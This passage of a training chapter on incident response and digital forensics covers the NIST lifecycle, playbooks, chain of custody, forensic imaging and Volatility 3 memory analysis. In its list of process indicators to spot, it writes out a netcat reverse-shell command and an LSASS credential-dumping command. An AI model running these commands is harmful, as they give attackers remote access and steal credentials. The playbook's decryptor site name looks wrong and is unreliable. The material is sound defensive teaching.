# Chapter 22: Incident Response & Digital Forensics

> **Masterclass Level** | Cross-Platform (Kali Linux & BlackArch) | Real Tools, Real Commands, Real Artifacts

---

## Table of Contents

1. [Incident Response Framework](#1-incident-response-framework)
2. [Digital Forensics Fundamentals](#2-digital-forensics-fundamentals)
3. [Memory Forensics with Volatility 3](#3-memory-forensics-with-volatility-3)
4. [Windows Forensics](#4-windows-forensics)
5. [Linux Forensics](#5-linux-forensics)
6. [Network Forensics](#6-network-forensics)
7. [Malware Triage in IR](#7-malware-triage-in-ir)
8. [Forensic Reporting & Legal Considerations](#8-forensic-reporting--legal-considerations)
9. [Alex & Jordan Expert Discussion](#9-alex--jordan-expert-discussion)
10. [Top 10 IR & Forensics Interview Questions](#10-top-10-ir--forensics-interview-questions)

---

## 1. Incident Response Framework

### What is Incident Response and Why Does It Matter?

Imagine your house catches fire. You do not stand there reading a manual about fire chemistry. You have a plan: call 911, get people out, grab the fire extinguisher if safe, meet at the mailbox. Incident Response (IR) is exactly that — a pre-planned, rehearsed, structured approach to dealing with cybersecurity fires before, during, and after they happen.

Without IR, organizations fumble. They delete logs trying to "clean up." They reboot servers destroying volatile evidence. They call the wrong people. They pay ransoms without checking if decryptors exist. They violate breach notification laws because nobody knew the 72-hour clock started ticking. IR is what separates organizations that survive breaches from organizations that collapse under them.

The gold standard framework is **NIST SP 800-61 Rev 2** — the National Institute of Standards and Technology's Computer Security Incident Handling Guide. It is free, battle-tested, and used by governments, Fortune 500 companies, and small businesses alike.

---

### The NIST SP 800-61 IR Lifecycle

```
+------------------------------------------------------------------+
|                    NIST SP 800-61 IR LIFECYCLE                   |
+------------------------------------------------------------------+
|                                                                  |
|  +-------------+     +------------------+     +--------------+  |
|  |             |     |                  |     |              |  |
|  | PREPARATION |---->| DETECTION &      |---->| CONTAINMENT  |  |
|  |             |     | ANALYSIS         |     | ERADICATION  |  |
|  | * IR Plan   |     |                  |     | & RECOVERY   |  |
|  | * Playbooks |     | * Alerts/SIEM    |     |              |  |
|  | * Team      |     | * Triage         |     | * Isolate    |  |
|  | * Tools     |     | * Classify P1-P4 |     | * Remove     |  |
|  | * Training  |     | * Escalate       |     | * Restore    |  |
|  | * Retainer  |     | * Document       |     | * Validate   |  |
|  |             |     |                  |     |              |  |
|  +-------------+     +------------------+     +--------------+  |
|         ^                                            |          |
|         |                                            v          |
|         |            +------------------+            |          |
|         |            |                  |            |          |
|         +------------| POST-INCIDENT    |<-----------+          |
|                      | ACTIVITY         |                       |
|                      |                  |                       |
|                      | * Root cause     |                       |
|                      | * Lessons learned|                       |
|                      | * Report         |                       |
|                      | * Improve plan   |                       |
|                      |                  |                       |
|                      +------------------+                       |
+------------------------------------------------------------------+
```

The lifecycle is a **loop**, not a straight line. Each incident teaches you something that improves your preparation for the next one.

---

### Phase 1: Preparation

Preparation is everything you do **before** an incident happens. It is the most important phase and the most neglected. Organizations that skip preparation spend three times as long responding to incidents.

**IR Policy and Plan**

The IR plan is a formal document that defines:
- What constitutes an "incident" at your organization
- Who has authority to declare an incident
- Who gets notified (legal, executives, regulators, customers)
- How you communicate (encrypted channels — assume your email is compromised)
- What your regulatory obligations are (GDPR 72-hour notification, HIPAA 60-day, PCI-DSS requirements)

**IR Team Composition and Roles**

```
+--------------------------------------------------------------+
|                    IR TEAM STRUCTURE                         |
+--------------------------------------------------------------+
|                                                              |
|  IR LEAD (Incident Commander)                                |
|  - Owns the incident end-to-end                              |
|  - Makes go/no-go decisions                                  |
|  - Coordinates all workstreams                               |
|  - Single point of contact for executives                    |
|                                                              |
|  FORENSICS ANALYST                                           |
|  - Acquires and analyzes evidence                            |
|  - Memory dumps, disk images, log extraction                 |
|  - Maintains chain of custody                                |
|  - Runs Volatility, Autopsy, FTK                             |
|                                                              |
|  THREAT HUNTER                                               |
|  - Proactively searches for attacker activity                |
|  - Runs SIEM queries, hunts IoCs across environment          |
|  - Identifies scope: how many systems are affected           |
|  - Uses tools: Velociraptor, OSQuery, Carbon Black           |
|                                                              |
|  MALWARE ANALYST                                             |
|  - Reverse engineers malware samples                         |
|  - Identifies capabilities, C2 infrastructure                |
|  - Sandbox analysis, static and dynamic analysis             |
|                                                              |
|  LEGAL COUNSEL                                               |
|  - Advises on regulatory notification requirements           |
|  - Manages attorney-client privilege for IR work product     |
|  - Coordinates with law enforcement if needed                |
|  - Reviews external communications                           |
|                                                              |
|  COMMUNICATIONS (PR/COMMS)                                   |
|  - Drafts customer notifications                             |
|  - Manages press inquiries                                   |
|  - Coordinates with IR lead on what can be disclosed         |
|                                                              |
|  EXTERNAL DFIR RETAINER                                      |
|  - Third-party firm (Mandiant, CrowdStrike, Coveware)        |
|  - Called when internal capacity is exceeded                 |
|  - Provides specialized expertise (ransomware negotiation)   |
|  - Pre-signed retainer = faster response                     |
|                                                              |
+--------------------------------------------------------------+
```

**IR Retainers — Having a DFIR Firm on Speed Dial**

A retainer is a pre-negotiated contract with a Digital Forensics and Incident Response (DFIR) firm. Think of it like having a lawyer on retainer — you pay a monthly fee so that when disaster strikes, they pick up the phone immediately instead of making you wait in a queue.

Why this matters: During a major ransomware attack, every hour costs money. Organizations that have to cold-call a DFIR firm, negotiate contracts, and wait for NDAs while their business burns waste 12-48 hours before help arrives. Retainer customers get called back in under an hour.

Major DFIR retainer providers:
- **Mandiant (Google)** — nation-state level expertise
- **CrowdStrike Services** — endpoint-focused, excellent for ransomware
- **Coveware** — ransomware negotiation specialists
- **Kroll** — strong legal/forensics combination
- **Secureworks** — broad enterprise IR

**Playbooks (Runbooks)**

A playbook is a pre-written, step-by-step guide for handling a specific type of incident. You write it before the incident, when you are calm and can think clearly. During an incident, you follow it without having to invent the process under pressure.

Common playbook types:

```
RANSOMWARE PLAYBOOK (abbreviated):
Step 1:  Do NOT reboot any systems
Step 2:  Disconnect affected systems from network (do NOT power off)
Step 3:  Preserve memory dumps from affected systems
Step 4:  Identify patient zero — which system was infected first?
Step 5:  Check backups — are they intact or also encrypted?
Step 6:  Identify ransomware family (ransom note, file extension)
Step 7:  Check no-ransom.org for free decryptors
Step 8:  Determine scope — how many systems, what data
Step 9:  Notify legal, executives, cyber insurance
Step 10: Decide: rebuild from scratch or restore from backup
Step 11: Rebuild in isolated network segment
Step 12: Restore critical systems first (domain controllers, databases)
Step 13: Post-incident review

BEC (BUSINESS EMAIL COMPROMISE) PLAYBOOK (abbreviated):
Step 1:  Identify compromised account
Step 2:  Reset password + revoke all active sessions immediately
Step 3:  Enable MFA if not already enabled
Step 4:  Check email forwarding rules (attackers set these to persist)
Step 5:  Check inbox rules (hiding security alerts, payment notifications)
Step 6:  Review OAuth app consent grants (persistent access without password)
Step 7:  Pull Microsoft 365 Unified Audit Log for last 90 days
Step 8:  Identify all emails sent from compromised account
Step 9:  Check for wire transfer fraud, invoice manipulation
Step 10: Notify finance team to hold any pending payments
Step 11: Contact bank immediately if wire transfer occurred
Step 12: Notify affected third parties (customers, vendors emailed)
```

**Tools Prepared in Advance**

Organizations should have these ready before incidents happen:

| Category | Tool | Purpose |
|----------|------|---------|
| Memory acquisition | WinPmem, LiME, Magnet RAM Capture | Capture RAM before reboot |
| Disk imaging | FTK Imager, dcfldd, ewfacquire | Forensic disk copies |
| Live response | Velociraptor, OSQuery, Carbon Black | Hunt across many endpoints |
| SIEM | Splunk, Microsoft Sentinel, Elastic SIEM | Centralized log analysis |
| EDR | CrowdStrike Falcon, SentinelOne, Defender XDR | Endpoint telemetry |
| Communication | Signal, encrypted Slack workspace | Out-of-band comms |
| Documentation | Case management: TheHive, JIRA | Track all actions |

**Training and Exercises**

- **Tabletop exercises**: Discussion-based simulations (no actual systems). Team talks through how they would handle a ransomware scenario. Best for testing decision-making and communication.
- **Red team / blue team exercises**: Simulated attacks against real systems. Tests detection and response capabilities.
- **Purple team exercises**: Red and blue work together, sharing information, to improve detection logic.

---

### Phase 2: Detection & Analysis

Detection is about finding out something bad is happening. Analysis is about understanding what it is.

**Detection Sources**

```
+------------------------------------------------------+
|            DETECTION INPUT SOURCES                   |
+------------------------------------------------------+
|                                                      |
|  AUTOMATED DETECTION                                 |
|  +-----------+   +-----------+   +-----------+       |
|  |   SIEM    |   |    EDR    |   |    IDS    |       |
|  | (Splunk,  |   | (Falcon,  |   | (Snort,   |       |
|  | Sentinel) |   | S1, MDXR) |   | Suricata) |       |
|  +-----------+   +-----------+   +-----------+       |
|                                                      |
|  HUMAN DETECTION                                     |
|  +-----------+   +-----------+   +-----------+       |
|  |   User    |   |  SOC      |   |  Threat   |       |
|  |  Report   |   | Analyst   |   |  Intel    |       |
|  | "Something|   | (L1/L2/L3)|   | (OSINT,   |       |
|  | is wrong" |   |           |   | dark web) |       |
|  +-----------+   +-----------+   +-----------+       |
|                                                      |
|  EXTERNAL NOTIFICATION                               |
|  +-----------+   +-----------+   +-----------+       |
|  |    FBI    |   |  Partner  |   | Researcher|       |
|  |   CISA    |   |  Company  |   | (bug      |       |
|  |           |   | (breach   |   | bounty)   |       |
|  |           |   | spread)   |   |           |       |
|  +-----------+   +-----------+   +-----------+       |
+------------------------------------------------------+
```

**Incident Classification: P1 to P4**

Severity classification determines how fast you respond and who gets woken up at 3am.

```
+------------------------------------------------------------+
|              INCIDENT SEVERITY CLASSIFICATION              |
+------------------------------------------------------------+
|                                                            |
|  P1 - CRITICAL                                             |
|  Response Time: IMMEDIATE (within 15 minutes)              |
|  Notification: C-Suite, Legal, Board if needed             |
|  Examples:                                                 |
|  - Active ransomware encrypting production systems         |
|  - Confirmed data breach of PII/financial data             |
|  - Nation-state actor with persistent access               |
|  - Core infrastructure (AD, DNS, email) compromised        |
|  - Critical safety system compromise                       |
|                                                            |
|  P2 - HIGH                                                 |
|  Response Time: Within 1 hour                              |
|  Notification: IR Lead, CISO, affected department heads    |
|  Examples:                                                 |
|  - Malware on corporate endpoints (not yet spread)         |
|  - Compromised privileged account (admin, service acct)    |
|  - Confirmed intrusion, scope unknown                      |
|  - Data exfiltration suspected                             |
|                                                            |
|  P3 - MEDIUM                                               |
|  Response Time: Within 4 hours (business hours)            |
|  Notification: Security team, manager                      |
|  Examples:                                                 |
|  - Phishing email with successful credential capture       |
|  - Suspicious but unconfirmed activity                     |
|  - Single user account compromise, no privilege escalation |
|  - Policy violation with potential security impact         |
|                                                            |
|  P4 - LOW                                                  |
|  Response Time: Within 24 hours                            |
|  Notification: Security team only                          |
|  Examples:                                                 |
|  - Failed login attempts (no success)                      |
|  - Spam/phishing email not clicked                         |
|  - Security tool false positive after investigation        |
|  - Minor policy violation, no data at risk                 |
+------------------------------------------------------------+
```

**The Analysis Process**

When an alert fires, the SOC analyst must determine:
1. Is this real or a false positive?
2. If real, what happened?
3. What systems are affected?
4. What is the business impact?
5. Does this warrant escalation?

Documentation during analysis is critical. Every action taken, every artifact found, every timestamp observed goes into the case management system (TheHive, JIRA, or even a shared document). During litigation, "we don't remember exactly what we did" is catastrophic.

---

### Phase 3: Containment, Eradication & Recovery

**Containment** stops the bleeding. **Eradication** removes the threat. **Recovery** restores normal operations.

**Containment Strategies**

```
SHORT-TERM CONTAINMENT (immediate, buys time):
- Network isolation: Move compromised host to quarantine VLAN
- Block malicious IPs/domains at firewall and DNS
- Disable compromised accounts (do NOT delete — preserve forensic value)
- Revoke active sessions (Microsoft 365, VPN, SSO)
- Block malicious email senders/domains

LONG-TERM CONTAINMENT (while eradication is planned):
- Deploy temporary firewall rules
- Increase logging verbosity on affected systems
- Monitor attacker's remaining access (careful: legal/ethical considerations)
- Patch vulnerabilities being actively exploited

ERADICATION:
- Remove malware (but image first — preserve evidence)
- Delete unauthorized accounts and SSH keys
- Remove malicious persistence mechanisms (scheduled tasks, registry run keys)
- Patch the vulnerability used for initial access
- Reset all potentially compromised credentials

RECOVERY:
- Restore systems from clean backups (verify backup integrity first)
- Rebuild systems from scratch if backups are untrusted
- Restore in isolated network segment, validate, then reconnect
- Monitor closely for 30-90 days post-recovery for attacker return
- Validate business functionality before declaring recovery complete
```

**The "Don't Reboot" Rule**

One of the most common mistakes during IR: someone reboots a compromised server "to fix it." This destroys:
- Running processes (malware in memory)
- Network connections (active C2 connections)
- Command history in memory
- Open file handles
- Encryption keys (ransomware, BitLocker)
- All RAM contents

Unless the system is actively destroying data or spreading to other systems, **do not reboot until memory has been acquired**.

---

### Phase 4: Post-Incident Activity

This is where learning happens. Done properly, every incident makes your organization stronger.

**Lessons Learned Meeting**

Held 1-2 weeks after incident closure. Attendees: everyone involved in the response. The goal is blameless post-mortem — focus on systems and processes, not people.

Questions to answer:
- What exactly happened and in what order? (Timeline reconstruction)
- What was the root cause?
- What detection gaps allowed this to happen?
- What slowed down our response?
- What did we do well?
- What specific changes will prevent recurrence?

**IR Report Structure**

A final IR report typically contains:
1. Executive Summary (non-technical, 1 page)
2. Incident Timeline
3. Technical Findings (detailed)
4. Root Cause Analysis
5. Impact Assessment (data affected, systems affected, business impact)
6. Recommendations (immediate and long-term)
7. Appendices (evidence, tool outputs, IOCs)

**Metrics to Track**

- **MTTD**: Mean Time to Detect (from breach to detection)
- **MTTR**: Mean Time to Respond (from detection to containment)
- **MTTE**: Mean Time to Eradicate
- **Dwell time**: How long attacker was in the environment undetected (industry average: 16-21 days)

---

## 2. Digital Forensics Fundamentals

### What Is Digital Forensics?

Digital forensics is the science of collecting, preserving, analyzing, and presenting digital evidence in a way that is legally defensible. Think of it like CSI for computers — except the "crime scene" might be a 10TB RAID array, a cloud storage bucket, or a smartphone, and the "evidence" is timestamps, log entries, deleted files, and memory dumps.

The stakes are high. Done wrong:
- Evidence is inadmissible in court
- Criminals go free
- Civil lawsuits are lost
- Regulatory penalties increase

Done right:
- Attackers are prosecuted
- Insurance claims are validated
- Regulatory compliance is demonstrated
- Organizations understand exactly what happened

### The Four Pillars of Forensics

```
+----------------------------------------------------------+
|              FOUR PILLARS OF DIGITAL FORENSICS           |
+----------------------------------------------------------+
|                                                          |
|  1. PRESERVE                                             |
|  +---------------------------------------------------+   |
|  | Make forensic copy BEFORE anything else           |   |
|  | Use write blockers to prevent modification        |   |
|  | Hash original AND copy (MD5 + SHA-256)            |   |
|  | Store original in evidence bag, work from copy    |   |
|  +---------------------------------------------------+   |
|                                                          |
|  2. DOCUMENT                                             |
|  +---------------------------------------------------+   |
|  | Chain of custody form: who, what, when, where     |   |
|  | Photograph physical evidence                      |   |
|  | Record every action taken                         |   |
|  | Note system state at time of collection           |   |
|  +---------------------------------------------------+   |
|                                                          |
|  3. ANALYZE                                              |
|  +---------------------------------------------------+   |
|  | Work only on forensic copies                      |   |
|  | Use validated forensic tools                      |   |
|  | Document findings with supporting evidence        |   |
|  | Maintain objectivity — follow evidence anywhere   |   |
|  +---------------------------------------------------+   |
|                                                          |
|  4. REPORT                                               |
|  +---------------------------------------------------+   |
|  | Written in plain language (jury must understand)  |   |
|  | Conclusions supported by specific artifacts       |   |
|  | Methodology explained and reproducible            |   |
|  | Limitations acknowledged honestly                 |   |
|  +---------------------------------------------------+   |
+----------------------------------------------------------+
```

### Order of Volatility

This is fundamental: collect evidence in order from **most volatile** (disappears fastest) to **least volatile** (persists longest). A power outage during your investigation should cost you the minimum possible evidence.

```
+------------------------------------------------------------+
|                  ORDER OF VOLATILITY                       |
|         (Collect TOP to BOTTOM — most to least)            |
+------------------------------------------------------------+
|                                                            |
|  MOST VOLATILE                                             |
|  +--------------------------------------------------------+|
|  | 1. CPU Registers & Cache                               ||
|  |    - Current processor state                           ||
|  |    - L1/L2/L3 cache contents                           ||
|  |    - Lost instantly on context switch or halt          ||
|  |    - Almost never practically captured                 ||
|  +--------------------------------------------------------+|
|                                                            |
|  +--------------------------------------------------------+|
|  | 2. Kernel Tables, ARP Cache, Routing Tables            ||
|  |    - ARP cache: IP-to-MAC mappings (arp -a)            ||
|  |    - Routing table: network path info                  ||
|  |    - Kernel network connections                        ||
|  |    - Lost on reboot or network change                  ||
|  +--------------------------------------------------------+|
|                                                            |
|  +--------------------------------------------------------+|
|  | 3. Memory (RAM)                                        ||
|  |    - Running processes and their state                 ||
|  |    - Encryption keys                                   ||
|  |    - Open network connections                          ||
|  |    - Injected shellcode (fileless malware)             ||
|  |    - Plaintext passwords (Mimikatz target)             ||
|  |    - 4GB to 512GB+ — capture with WinPmem/LiME        ||
|  |    - LOST ON REBOOT                                    ||
|  +--------------------------------------------------------+|
|                                                            |
|  +--------------------------------------------------------+|
|  | 4. Running Processes & Network Connections             ||
|  |    - Process list (ps, tasklist)                       ||
|  |    - Open files per process (lsof, handle.exe)         ||
|  |    - Active network connections (netstat, ss)          ||
|  |    - Logged-in users (who, query user)                 ||
|  +--------------------------------------------------------+|
|                                                            |
|  +--------------------------------------------------------+|
|  | 5. Disk (Persistent Storage)                           ||
|  |    - Files, directories, deleted file remnants         ||
|  |    - Registry (Windows)                                ||
|  |    - Log files (if not rotated)                        ||
|  |    - Survives reboots; modified by OS activity         ||
|  +--------------------------------------------------------+|
|                                                            |
|  +--------------------------------------------------------+|
|  | 6. Remote Logging & Monitoring Data                    ||
|  |    - SIEM logs (Splunk, Sentinel)                      ||
|  |    - EDR telemetry                                     ||
|  |    - Firewall logs                                     ||
|  |    - Cloud audit logs (CloudTrail, Azure Monitor)      ||
|  +--------------------------------------------------------+|
|                                                            |
|  LEAST VOLATILE                                            |
|  +--------------------------------------------------------+|
|  | 7. Physical Configuration & Network Topology           ||
|  |    - Network diagrams                                  ||
|  |    - Physical hardware configuration                   ||
|  |    - Network device configs (switches, routers)        ||
|  |    - Does not change during normal incident            ||
|  +--------------------------------------------------------+|
+------------------------------------------------------------+
```

### Chain of Custody

Chain of custody is the documented, unbroken record of who had access to evidence, when, and what they did with it. Break the chain of custody and evidence may become inadmissible.

**Chain of Custody Form Elements:**
- Case number
- Evidence item number
- Description of evidence (make, model, serial number, capacity)
- Date and time collected
- Location collected from
- Collected by (name, badge/employee number)
- Every transfer: from whom, to whom, date, time, reason
- Storage location (evidence locker number, temperature, humidity if relevant)
- Hash values (MD5, SHA-256) at collection AND any subsequent handling

**Real-World Example:**
```
EVIDENCE ITEM #001
Case: IR-2024-0847
Description: Seagate 4TB HDD, S/N: WD-XXXXX, from server SVR-PROD-07
Collected: 2024-03-15 14:23 UTC by Jane Smith (Badge #4421)
Original location: Server rack B, slot 3, datacenter NYC-DC-02
MD5 (original):  a7b3c9d1e5f2a8b4c6d0e2f4a6b8c0d2
SHA256 (original): 3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4

Transfer 1: Jane Smith -> Evidence Locker #12, 2024-03-15 15:45 UTC
Transfer 2: Evidence Locker #12 -> John Doe (Forensic Lab), 2024-03-16 09:00 UTC
  MD5 (verified before lab work): a7b3c9d1e5f2a8b4c6d0e2f4a6b8c0d2 [MATCH]
Transfer 3: John Doe -> Evidence Locker #12, 2024-03-18 17:30 UTC
```

### Write Blockers

A write blocker is a device (hardware) or software that allows you to read a storage device without writing anything to it. Without a write blocker, simply connecting a hard drive to your computer modifies the evidence — the OS writes access timestamps, may swap to it, may modify metadata.

**Hardware Write Blockers** (preferred):
- **Tableau T35u** — USB 3.0 write blocker, industry standard
- **Wiebetech Forensic UltraDock** — supports SATA, SAS, USB
- Physically sit between the evidence drive and your forensic workstation
- Intercept all write commands at the hardware level
- No software failure mode — hardware enforces the protection

**Software Write Blockers**:
- **dc3dd** (Linux): `dd` replacement with built-in hashing
- **fsutil behavior set disableLastAccess 1** (Windows): reduces accidental writes
- Less reliable than hardware — OS bugs can bypass them
- Acceptable in controlled environments when hardware unavailable

### Forensic Imaging

A forensic image is a **bit-for-bit copy** of a storage device — not just files, but every sector including deleted file space, slack space, unallocated space, and file system metadata.

**Common Imaging Commands**

```bash
# dd — the original, on every Unix system
# if = input file (source), of = output file (destination)
# bs = block size (4096 = 4KB, faster), conv=noerror (skip bad sectors)
# sync = fill bad sector gaps with zeros so offsets stay correct
dd if=/dev/sda of=/mnt/usb/image.dd bs=4096 conv=noerror,sync

# dcfldd — enhanced dd with built-in hashing and progress
dcfldd if=/dev/sda of=/mnt/evidence/image.dd \
    hash=md5,sha256 \
    hashwindow=1G \
    hashlog=/mnt/evidence/image.hashlog \
    bs=4096 \
    conv=noerror,sync

# ewfacquire — creates E01 (Expert Witness Format) images
# E01 = forensic standard, includes metadata, built-in hash, compression
ewfacquire -t /mnt/evidence/image \
    -c fast \
    -m removable \
    -u \
    /dev/sda
# Output: image.E01, image.E02, ... (split files)

# FTK Imager (Windows GUI + CLI) — industry standard
# Produces E01 or raw DD images
# Includes hash verification, compression options

# Verify image integrity after imaging
md5sum /mnt/evidence/image.dd > /mnt/evidence/image.md5
sha256sum /mnt/evidence/image.dd > /mnt/evidence/image.sha256

# Compare hash of original vs image
# If they match, the copy is forensically sound
```

**Image Formats Comparison**

| Format | Extension | Pros | Cons |
|--------|-----------|------|------|
| Raw | .dd, .img | Universal compatibility, simple | No built-in compression/metadata |
| E01 | .E01 | Industry standard, metadata, compression, hash | Proprietary (though open spec) |
| AFF4 | .aff4 | Open standard, modern, cloud-aware | Less tool support |
| VMDK/VHD | .vmdk | VM snapshots, easy to mount | Not forensically pure |

**Hash Verification Workflow**

```
+------------------------------------------+
|        HASH VERIFICATION WORKFLOW        |
+------------------------------------------+
|                                          |
|  BEFORE IMAGING:                         |
|  Hash original drive                     |
|  MD5: a7b3c9d1e5f2... (write this down)  |
|                                          |
|  DURING IMAGING:                         |
|  Write blocker prevents modification     |
|  Copy created sector by sector           |
|                                          |
|  AFTER IMAGING:                          |
|  Hash the image file                     |
|  MD5: a7b3c9d1e5f2... (must match!)      |
|                                          |
|  MATCH = forensically sound copy         |
|  NO MATCH = something went wrong,        |
|             image is inadmissible        |
+------------------------------------------+
```

---

## 3. Memory Forensics with Volatility 3

### Why Memory Forensics Is Non-Negotiable

Disk forensics tells you what an attacker left behind. Memory forensics tells you what an attacker was **doing right now**. Modern attackers know this distinction and have adapted — they live in memory to avoid leaving traces on disk.

**Fileless Malware** loads directly into memory from:
- PowerShell scripts (never touch disk)
- Process injection (code injected into legitimate processes like explorer.exe)
- Reflective DLL loading (DLL loaded from memory, no disk write)
- WMI persistence (malicious WMI subscriptions, executed in memory)

Without memory forensics, fileless malware is effectively invisible. The attacker runs, does their work, and when the machine reboots, all evidence is gone.

**What Lives in Memory That Is Forensically Gold:**
- Plaintext passwords (LSASS process on Windows)
- Encryption keys (ransomware keys, BitLocker, SSL/TLS session keys)
- Injected shellcode (the actual malicious code, even if packed/obfuscated on disk)
- Command and control URLs (in strings of malicious processes)
- Network connections (established, listening, time-wait)
- Process command line arguments (what was actually executed)
- Loaded DLLs and modules (malicious ones hiding in legitimate processes)

### Memory Acquisition

```
+--------------------------------------------------------------+
|                 MEMORY ACQUISITION TOOLS                     |
+--------------------------------------------------------------+
|                                                              |
|  WINDOWS                                                     |
|  +----------------------------------------------------------+|
|  | WinPmem (free, open source)                             ||
|  | winpmem_mini_x64_rc2.exe -o C:\memory.raw              ||
|  | winpmem_mini_x64_rc2.exe -o \\server\share\memory.raw  ||
|  |                                                         ||
|  | Magnet RAM Capture (free GUI tool)                      ||
|  | - Point-and-click memory acquisition                    ||
|  | - Includes hash verification                            ||
|  | - Outputs .mem or .raw files                            ||
|  |                                                         ||
|  | DumpIt (Comae Technologies — now Magnet Forensics)      ||
|  | DumpIt.exe /OUTPUT memory.dmp                           ||
|  |                                                         ||
|  | FTK Imager (GUI, also captures memory)                  ||
|  | File > Capture Memory > Browse > Capture                ||
|  +----------------------------------------------------------+|
|                                                              |
|  LINUX                                                       |
|  +----------------------------------------------------------+|
|  | LiME (Linux Memory Extractor) — kernel module           ||
|  | # Load module and dump to file:                         ||
|  | insmod lime-5.15.0-generic.ko "path=/tmp/memory.lime    ||
|  |   format=lime"                                          ||
|  | # Or dump over network (avoids writing to disk):        ||
|  | insmod lime-5.15.0-generic.ko "path=tcp:4444            ||
|  |   format=lime"                                          ||
|  | # On collector machine:                                 ||
|  | nc 192.168.1.100 4444 > memory.lime                     ||
|  +----------------------------------------------------------+|
|                                                              |
|  VIRTUAL MACHINES (easiest option!)                          |
|  +----------------------------------------------------------+|
|  | VMware: Suspend VM = .vmem file (memory dump)           ||
|  | VirtualBox: Take snapshot = .sav file (memory dump)     ||
|  | Hyper-V: Checkpoint = VMRS file                         ||
|  | AWS EC2: Cannot dump memory directly — use SSM agent    ||
|  | Azure VM: Cannot dump memory directly                   ||
|  +----------------------------------------------------------+|
+--------------------------------------------------------------+
```

### Volatility 3 — Installation and Setup

Volatility 3 is the industry-standard open-source memory forensics framework. Version 3 is a complete rewrite in Python 3 — faster, better plugin architecture, no more symbol profiles for Windows (uses debug symbols automatically).

```bash
# Installation on Kali Linux or BlackArch
git clone https://github.com/volatilityfoundation/volatility3.git
cd volatility3
pip3 install -r requirements.txt

# Verify installation
python3 vol.py --help

# For Windows memory, download symbol pack (one-time, ~2GB):
# https://downloads.volatilityfoundation.org/volatility3/symbols/windows.zip
# https://downloads.volatilityfoundation.org/volatility3/symbols/linux.zip
# Extract to: volatility3/symbols/

# Basic usage pattern:
python3 vol.py -f <memory_dump_file> <plugin_name>

# On Kali, Volatility may be installed as:
vol -f memory.raw windows.info
```

### Volatility 3 Complete Workflow with Real Commands

```bash
# ============================================================
# STEP 1: SYSTEM IDENTIFICATION
# ============================================================
# Always start here — identifies OS version, memory image format
python3 vol.py -f memory.raw windows.info

# Output includes:
# Variable            Value
# Kernel Base         0xf8032000
# DTB                 0x1ad000
# Symbols             file:///volatility3/symbols/windows/ntkrnlmp.pdb/...
# Is64Bit             True
# IsPAE               False
# layer_name          WindowsIntel32e
# memory_layer        FileLayer
# KdVersionBlock      0xf8034c28
# Major/Minor         15.19041  (Windows 10)


# ============================================================
# STEP 2: PROCESS LISTING
# ============================================================
# Flat process list (from EPROCESS linked list)
python3 vol.py -f memory.raw windows.pslist

# Tree view showing parent-child relationships
python3 vol.py -f memory.raw windows.pstree

# Scan for hidden processes (walks pool allocations, not just linked list)
# Hidden processes disconnected from list still leave pool allocations
python3 vol.py -f memory.raw windows.psscan

# IMPORTANT: Compare pslist vs psscan output
# Processes in psscan but NOT pslist = potentially hidden (rootkit!)
# diff <(vol -f memory.raw windows.pslist) <(vol -f memory.raw windows.psscan)

# Suspicious process indicators:
# - svchost.exe NOT parented by services.exe
# - explorer.exe NOT parented by userinit.exe
# - Multiple instances of single-instance processes (lsass.exe, csrss.exe)
# - Process names with subtle typos (svch0st.exe, Iexplore.exe with capital I)
# - Processes running from unusual paths (C:\Temp\, C:\Users\Public\)


# ============================================================
# STEP 3: PROCESS INJECTION DETECTION (KEY FOR MALWARE)
# ============================================================
# malfind = finds injected code in unexpected places
# Looks for: executable memory in non-image regions, MZ headers in heap
python3 vol.py -f memory.raw windows.malfind

# Output includes:
# PID   Process   Start              End        Tag   Protection  Hexdump
# 1234  explorer  0x0000012300000000 0x000001230 Vadm  PAGE_EXECUTE_READWRITE
# 4d 5a 90 00...  (MZ header = Windows executable loaded here!)

# malfind with output to file for further analysis:
python3 vol.py -f memory.raw windows.malfind --dump

# This creates extracted memory segments you can analyze with:
# file suspicious.dmp           -> identifies file type
# strings suspicious.dmp        -> extract printable strings
# clamscan suspicious.dmp       -> AV scan
# Submit to VirusTotal via hash

# Targeted malfind for specific process:
python3 vol.py -f memory.raw windows.malfind --pid 1234


# ============================================================
# STEP 4: NETWORK CONNECTIONS
# ============================================================
# Active and recently closed network connections
python3 vol.py -f memory.raw windows.netstat

# Scan for connection structures (catches more, including terminated)
python3 vol.py -f memory.raw windows.netscan

# Output includes:
# Offset   Proto  LocalAddr       LocalPort  ForeignAddr     ForeignPort  State   PID  Owner
# 0x...    TCPv4  192.168.1.100   49321      185.220.101.45  443          ESTABLISHED 4512  powershell.exe

# Suspicious indicators:
# - powershell.exe or cmd.exe with network connections
# - Connections to unusual ports (4444, 8080, 1337, 31337)
# - Multiple connections to same external IP at regular intervals (C2 beacon)
# - Processes that should never have network access (notepad.exe, calc.exe)


# ============================================================
# STEP 5: COMMAND LINE ARGUMENTS
# ============================================================
# Shows what command line was used to start each process
python3 vol.py -f memory.raw windows.cmdline

# Critical for spotting:
# - Obfuscated PowerShell: powershell -enc <base64 blob>
# - Reverse shells: nc.exe 192.168.1.1 4444 -e cmd.exe
# - Credential dumping: procdump -ma lsass.exe
# - Living off the land: wmic, certutil, bitsadmin used maliciously

# Decode base64 PowerShell inline:
# echo <base64_blob> | base64 -d | iconv -f UTF-16LE -t UTF-8


# ============================================================
# STEP 6: DLL LIST PER PROCESS
# ============================================================
# Lists all DLLs loaded by a specific process
python3 vol.py -f memory.raw windows.dlllist --pid 1234

# Look for:
# - DLLs loaded from unusual paths (C:\Temp\, C:\Users\)
# - DLLs with random names (a8f3bc92.dll)
# - Known DLL names loaded from wrong location (kernel32.dll from C:\Temp\)
#   This is DLL search order hijacking


# ============================================================
# STEP 7: REGISTRY HIVES
# ============================================================
# List all registry hives loaded in memory
python3 vol.py -f memory.raw windows.registry.hivelist

# Print specific registry key
python3 vol.py -f memory.raw windows.registry.printkey \
    --key "SOFTWARE\Microsoft\Windows\CurrentVersion\Run"

# Print registry key from specific hive
python3 vol.py -f memory.raw windows.registry.printkey \
    --offset 0xe1035b60 \
    --key "Software\Microsoft\Windows\CurrentVersion\Run"


# ============================================================
# STEP 8: DUMP FILES AND PROCESSES
# ============================================================
# Dump all files cached in memory
python3 vol.py -f memory.raw windows.dumpfiles

# Dump files matching specific pattern
python3 vol.py -f memory.raw windows.dumpfiles --filter "malware"

# Dump specific process memory
python3 vol.py -f memory.raw windows.memmap --pid 1234 --dump

# Dump process executable from memory
python3 vol.py -f memory.raw windows.procdump --pid 1234 --dump


# ============================================================
